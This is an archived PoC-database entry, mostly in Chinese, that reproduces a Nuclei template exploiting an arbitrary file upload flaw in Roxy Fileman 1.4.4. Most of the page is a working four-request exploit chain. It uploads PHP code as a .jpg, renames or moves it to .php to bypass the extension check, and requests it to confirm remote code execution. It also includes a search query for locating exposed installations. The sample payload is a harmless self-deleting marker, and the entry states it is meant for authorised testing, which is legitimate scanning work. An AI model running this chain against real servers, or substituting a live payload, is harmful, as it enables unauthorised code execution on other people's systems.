---
title: 'roxyfileman-fileupload: Roxy Fileman 1.4.4 - Arbitrary File Upload'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Roxy Fileman
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/roxyfileman-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/f0eL2Yh0sO196jMDSV1n3wzaQny4OpC3_XYxyWh872oB72Xbm9oR9T-6-X5h8m1pavkRvalJWZpRvs-ZzHVbfdn0P7IcLxlfBaMu
references:
- https://www.exploit-db.com/exploits/39963
- https://advisories.checkpoint.com/defense/advisories/public/2022/cpai-2018-2212.html
- https://s4e.io/tools/roxy-fileman-improper-file-process-scanner
- https://www.cvedetails.com/version/1406500/Roxyfileman-Roxy-Fileman-1.4.4.html
- https://feedly.com/cve/vendors/roxyfileman
- https://www.exploit-db.com/exploits/51355
- https://packetstorm.news/files/166585/Roxy-File-Manager-1.4.5-PHP-File-Upload-Restriction-Bypass.html
- https://github.com/advisories/GHSA-jf88-mw32-x424
- https://vulners.com/nuclei/NUCLEI:CVE-2018-20526
- https://www.nmmapper.com/st/exploitdetails/46172/40679/roxy-fileman-145-arbitrary-file-download/
---

# roxyfileman-fileupload: Roxy Fileman 1.4.4 - Arbitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/f0eL2Yh0sO196jMDSV1n3wzaQny4OpC3_XYxyWh872oB72Xbm9oR9T-6-X5h8m1pavkRvalJWZpRvs-ZzHVbfdn0P7IcLxlfBaMu) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Roxy Fileman
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Roxy Fileman 1.4.4 is susceptible to remote code execution via the FORBIDDEN_UPLOADS setting, which is checked when renaming an existing file to a new file extension. An attacker can bypass this check and rename already uploaded files to any extension using the move function, which does not perform any checks.

## PoC

```yaml
id: roxyfileman-fileupload

info:
  name: Roxy Fileman 1.4.4 - Arbitrary File Upload
  author: DhiyaneshDK
  severity: high
  description: |
    Roxy Fileman 1.4.4 is susceptible to remote code execution via the FORBIDDEN_UPLOADS setting, which is checked when renaming an existing file to a new file extension. An attacker can bypass this check and rename already uploaded files to any extension using the move function, which does not perform any checks.
  reference:
    - https://www.exploit-db.com/exploits/39963
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 8.8
    cwe-id: CWE-434
  metadata:
    verified: true
    max-request: 4
    google-query: intitle:"Roxy file manager"
  tags: misconfig,edb,roxy,fileman,rce,fileupload,intrusive,vuln

http:
  - raw:
      - |
        POST /php/upload.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary6rbEqFAMRkE0RAB7

        ------WebKitFormBoundary6rbEqFAMRkE0RAB7
        Content-Disposition: form-data; name="action"

        upload
        ------WebKitFormBoundary6rbEqFAMRkE0RAB7
        Content-Disposition: form-data; name="method"

        ajax
        ------WebKitFormBoundary6rbEqFAMRkE0RAB7
        Content-Disposition: form-data; name="d"

        /app/Uploads
        ------WebKitFormBoundary6rbEqFAMRkE0RAB7
        Content-Disposition: form-data; name="files[]"; filename="{{randstr}}.jpg"
        Content-Type: image/jpeg

        <?php
        echo md5('roxyfileman-fileupload');unlink(__FILE__);
        ?>

        ------WebKitFormBoundary6rbEqFAMRkE0RAB7--
      - |
        POST /php/renamefile.php?f=%2Fapp%2FUploads%2F{{randstr}}.jpg&n={{randstr}}.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8
        X-Requested-With: XMLHttpRequest

        f=%2Fapp%2FUploads%2F{{randstr}}.jpg&n={{randstr}}.php
      - |
        POST /php/movefile.php?f=%2Fapp%2FUploads%2F{{randstr}}.jpg&n=%2Fapp%2FUploads%2F{{randstr}}.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8
        X-Requested-With: XMLHttpRequest

        f=%2Fapp%2FUploads%2F{{randstr}}.jpg&n=%2Fapp%2FUploads%2F{{randstr}}.php
      - |
        GET /Uploads/{{randstr}}.php HTTP/1.1
        Host: {{Hostname}}

    host-redirects: true
    max-redirects: 2

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "99acb46eabd01958e22fae1792e83ca9"

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4a0a0047304502207b640ead7f5514570ebc9ab0131b4ca73f02127e615096c6865249e038d3d732022100ce20baed86c184f30d6a144bbc9563fa109cdc673a7b241e70c7baf6e6cdd260:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_roxyfileman-fileupload-roxy-fileman-1-4-4-arbitrary-file-upload.yaml`](../../pocs/2025/2025_roxyfileman-fileupload-roxy-fileman-1-4-4-arbitrary-file-upload.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/roxyfileman-fileupload.yaml
- https://www.exploit-db.com/exploits/39963
- https://advisories.checkpoint.com/defense/advisories/public/2022/cpai-2018-2212.html
- https://s4e.io/tools/roxy-fileman-improper-file-process-scanner
- https://www.cvedetails.com/version/1406500/Roxyfileman-Roxy-Fileman-1.4.4.html
- https://feedly.com/cve/vendors/roxyfileman
- https://www.exploit-db.com/exploits/51355
- https://packetstorm.news/files/166585/Roxy-File-Manager-1.4.5-PHP-File-Upload-Restriction-Bypass.html
- https://github.com/advisories/GHSA-jf88-mw32-x424
- https://vulners.com/nuclei/NUCLEI:CVE-2018-20526
- https://www.nmmapper.com/st/exploitdetails/46172/40679/roxy-fileman-145-arbitrary-file-download/
